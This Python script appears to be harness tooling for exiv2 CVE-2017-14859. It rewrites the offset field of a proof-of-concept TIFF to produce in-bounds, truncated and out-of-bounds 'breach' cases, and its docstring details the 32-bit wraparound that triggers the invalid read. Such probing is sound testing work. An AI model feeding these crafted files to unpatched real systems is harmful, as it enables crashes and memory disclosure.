#!/usr/bin/env python3
"""Generate invariant-probe cases for exiv2.cve-2017-14859.

Usage: tv14859_make_cases.py POC OUTDIR

POC is the shipped /testcase/005-invalid-mem.tiff. The crashing Nikon3
makernote entry (tag 0x0003, ASCII, count 6) has its 4-byte little-endian
value-offset field at file byte 650. readTiffEntry forms
  pData = pData_ + baseOffset() + offset
with baseOffset()=578 and the TIFF buffer size_=7807 (pData_..pLast_ span
7807 bytes). baseOffset() and offset are both uint32_t, so the guard
  baseOffset() + offset >= size_      (and the pLast_-pData size guard)
is evaluated mod 2^32, while the pointer arithmetic adds at full 64-bit
width. The read window [pData, pData+size) must stay inside the buffer; it
leaves the buffer exactly when base+V wraps past 2^32, i.e. V >= 2^32-578 =
4294966718. Each case rewrites only those 4 bytes and leaves the rest of the
PoC untouched, so the parser reaches the same entry on every case.

Cases (group = name without the trailing _<n>):
  inb_*    V keeps base+V in bounds  -> entry read in range, no breach
  trunc_*  V makes base+V >= size_ (no wrap) -> base guard truncates, no read
  breach_* V makes base+V wrap past 2^32 -> pData ~4 GB out, invariant broken
  poc      the unmodified PoC (equals breach_2)
OUTDIR gets one file per case plus cases.tsv (name, V, group).
"""
import struct
import sys
from pathlib import Path

OFF = 650  # file byte of the value-offset field (little-endian uint32)

CASES = [
    ("inb_0", 0),
    ("inb_1", 100),
    ("inb_2", 612),
    ("inb_3", 6000),
    ("inb_4", 7000),
    ("trunc_0", 7300),
    ("trunc_1", 8000),
    ("trunc_2", 50000),
    ("trunc_3", 1000000),
    ("trunc_4", 4294966717),   # base+V = 2^32-1, no wrap, >= size_ -> truncate
    ("breach_0", 4294966718),  # base+V = 2^32, wraps to 0 -> breach (first)
    ("breach_1", 4294967000),  # wraps to 282 -> breach
    ("breach_2", 4294967167),  # 0xFFFFFF7F, wraps to 449 -> breach (PoC value)
    ("breach_3", 4294967295),  # 0xFFFFFFFF, wraps to 577 -> breach
]


def main():
    poc, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    data = bytearray(poc.read_bytes())
    tsv = ["name\tV\tgroup"]
    # unmodified PoC
    (outdir / "poc").write_bytes(bytes(data))
    tsv.append(f"poc\t{struct.unpack('<I', data[OFF:OFF+4])[0]}\tpoc")
    for name, v in CASES:
        b = bytearray(data)
        b[OFF:OFF + 4] = struct.pack("<I", v)
        (outdir / name).write_bytes(bytes(b))
        tsv.append(f"{name}\t{v}\t{name.rsplit('_', 1)[0]}")
    (outdir / "cases.tsv").write_text("\n".join(tsv) + "\n")
    print(f"wrote {len(CASES)+1} cases to {outdir}")


if __name__ == "__main__":
    main()
